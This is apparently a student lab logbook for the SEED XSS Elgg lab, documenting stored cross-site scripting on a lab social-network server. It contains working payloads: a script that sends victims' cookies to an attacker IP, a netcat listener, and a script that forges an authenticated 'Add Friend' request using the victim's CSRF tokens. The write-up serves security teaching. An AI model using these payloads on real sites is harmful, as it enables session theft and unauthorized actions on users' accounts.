# LOGBOOK 7 - FSI - Grupo 4 - Turno 13
#### Team :

- Guilherme Sá, up202409670  
- Henrique Vilarinho, up202307037    
- Iara Brás, up202208825

# Introduction

In this lab we explored different types of Cross-Site Scripting (XSS) attacks using the Elgg social-networking platform.  
The idea was to see how stored XSS works, how cookies can be stolen, and how XSS can even be used to perform actions on behalf of another user (like adding a friend), as long as the malicious script runs inside their browser.

We followed Tasks 1–4 from the SEED XSS Elgg Lab, testing alert messages, cookie stealing, and forging authenticated requests.

---

# Task 1 — Making an Alert Window Pop Up

The objective of this task is to embed a JavaScript program in an Elgg profile, such that when another
user views your profile, the JavaScript program will be executed and an alert window will be displayed.
We edited Alice´s user profile and adding the following code to her profile´s brief description:

```html
<script>alert('XSS');</script>
```

Because Elgg does not sanitize input in that field, the script gets stored and executed whenever someone views that profile page.

![Task 1 – Inserting XSS Payload](./Pictures/Lab7_-_XSSInsert.png)
![Task 1 – Script Executes](./Pictures/Lab7_-_XSSMessage.png)

---

# Task 2 — Displaying the User’s Cookies

In Task2 we changed the payload to a code ,such that when another user views Alice´s profile, the user’s cookies will be displayed in the alert window.

```html
<script>alert(document.cookie);</script>
```

![Task 2 – Cookie Script](./Pictures/Lab7_-_GettingCookieScript.png)
![Task 2 – Cookie Alert](./Pictures/Lab7_-_CookieMessage.png)

---

# Task 3 — Stealing Cookies

In task3 we need the attacker to send the cookies to himself/herself. To achieve this, the malicious JavaScript code needs to send an HTTP
request to the attacker, with the cookies appended to the request.
We can do this by having the malicious JavaScript insert an img tag with its src attribute set to the
attacker’s machine. When the JavaScript inserts the img tag, the browser tries to load the image from the
URL in the src field; this results in an HTTP GET request sent to the attacker’s machine. The JavaScript
given below sends the cookies to the port 5555 of the attacker’s machine (with IP address 10.9.0.1),
where the attacker has a TCP server listening to the same port.

```html
<script>
document.write('<img src=http://10.9.0.1:5555?c=' + escape(document.cookie) + '>');
</script>
```

The browser sends the cookies to the attacker’s server, we can see by listening ourselves as if we were an attacker using the command:

```
nc -lknv 5555
```

![Task 3 – Attacker Receiving Cookie](./Pictures/Lab7_-_AttackerReceivingCookie.png)

---

# Task 4 — Automatically Adding Samy as a Friend

In this and next task, we will perform an attack similar to what Samy did to MySpace in 2005. We will write an XSS worm that adds Samy as a friend to any other user that visits Samy’s page.
For this, we need to write a malicious JavaScript program that forges HTTP requests directly from
the victim’s browser, without the intervention of the attacker.
To add a friend for the victim, we first find out how a legitimate user adds a friend in Elgg. More
specifically, we need to figure out what are sent to the server when a user adds a friend. Firefox’s HTTP
inspection tool can help us get the information. It can display the contents of any HTTP request message
sent from the browser. From the contents, we can identify all the parameters in the request. 
We inspected the normal “Add Friend” request in FireFox´s Network tools and get the URL of the request by adding Samy using Boby´s profile and reconstructed it using a stored XSS payload.
We introcuce the malicious javascript code in Samy´s About Me form on his profile page, using Text Mode, so our script doesnt get wrapped ands renderes useless.

![Task 4 – Captured URL](./Pictures/Lab7_-_GettingURL.png)

Key CSRF-related values:
- `__elgg_ts`
- `__elgg_token`

### Malicious Script

```html
<script type="text/javascript">
window.onload = function () {
    var Ajax = null;
    var ts    = "&__elgg_ts="    + elgg.security.token.__elgg_ts;
    var token = "&__elgg_token=" + elgg.security.token.__elgg_token;

    var base = "http://www.seed-server.com/action/friends/add?friend=59";
    var sendurl = base + ts + token;

    Ajax = new XMLHttpRequest();
    Ajax.open("GET", sendurl, true);
    Ajax.send();
}
</script>
```

As seen in the images below, when opening Samy´s Profile while logged in Boby´s profile, the malicious script runs and executes the request adding Samy as a friend appearing in Boby´s friend list.

![Task 4 – Script Execution After Opening Profile](./Pictures/Lab7_-_ScriptExecOpeningProfile.png)
![Task 4 – Samy Added as Friend](./Pictures/Lab7_-_SamyAsFriend.png)

---

# Task 4 Questions

### Q1 — Why are `__elgg_ts` and `__elgg_token` needed?
They are CSRF protections. The script uses the victim’s own tokens to make the forged request look legitimate.

### Q2 — If only Editor mode existed, would the attack still work?
Probably not. Editor mode sanitizes `<script>` tags, preventing raw JavaScript injection.

---

# Conclusion

This lab showed how dangerous stored XSS is:
- Attackers can run JS inside victims’ browsers.
- Cookies can be stolen.
- CSRF protections can be bypassed if XSS is present.
- Actions like “Add Friend” can be performed without the user’s consent.

---


### XSS Attack Type: Stored (Persistent) XSS   

This attack fits the Stored XSS category because the malicious JavaScript payload is permanently saved on the server.

**Injection Point**: The attacker inserts the malicious script into a persistent profile field.

**Mechanism**: The injected content is stored in the server’s database and later included in the HTML response delivered to any user who visits the compromised profile.

**Execution**: When a victim views the profile page, the stored malicious script is automatically loaded and executed in their browser.

### Why it isn't Reflected or DOM XSS:

**Not Reflected XSS**: Reflected XSS payloads are included in a single request and immediately reflected by the server in the response, the payload is never stored. In this lab, the payload is persistently stored in the database.

**Not DOM-Based XSS**: DOM XSS occurs when the vulnerability is entirely client-side, with the client-side JavaScript modifying the browser’s DOM using attacker-controllable data without involving server-side storage. Here, the malicious code originates from the server.